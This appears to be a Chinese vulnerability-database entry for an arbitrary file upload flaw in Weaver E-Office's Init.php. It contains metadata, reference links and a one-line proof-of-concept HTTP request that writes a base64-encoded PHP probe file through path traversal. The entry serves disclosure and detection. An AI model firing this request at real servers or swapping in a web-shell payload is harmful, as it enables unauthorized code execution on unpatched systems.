---
title: 泛微E-Office Init.php 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 泛微
product: 泛微E-Office
published: '2023-08-11'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/db68eb69-d6f7-430f-9622-fdc9e8cfad81
biupoc_url: https://poc.biu.life/ti/O08XbnDssiKIrjDqd0F5HsiBxce49aW3r4_qKqE-Ub4RPN_63Kxm4RcIhFVXx_4WnHU5x9dwdGiCWv4xvoV21UcHgdi_5oCM6dOk
references:
- https://www.cnblogs.com/pursue-security/p/17677388.html
- https://stack.chaitin.com/vuldb/detail/5d5ead69-abbb-4745-90fe-f78e251e4faf
---

# 泛微E-Office Init.php 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/O08XbnDssiKIrjDqd0F5HsiBxce49aW3r4_qKqE-Ub4RPN_63Kxm4RcIhFVXx_4WnHU5x9dwdGiCWv4xvoV21UcHgdi_5oCM6dOk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：泛微E-Office
- **收录日期**：2023-08-11
- **PoC 状态**：Public

## 描述

泛微E-Office Init.php 任意文件上传漏洞

## PoC

```http
GET /E-mobile/App/Init.php?m=createDo_Email&upload_file=PD9waHAgZWNobyBtZDUoJ290Z29seCcpO3VubGluayhfX0ZJTEVfXyk/Pg==&file_name=../dides.php HTTP/1.1
```

独立文件：[`pocs/2023/2023_泛微e-office-init-php-任意文件上传漏洞.http`](../../pocs/2023/2023_泛微e-office-init-php-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/db68eb69-d6f7-430f-9622-fdc9e8cfad81
- https://www.cnblogs.com/pursue-security/p/17677388.html
- https://stack.chaitin.com/vuldb/detail/5d5ead69-abbb-4745-90fe-f78e251e4faf
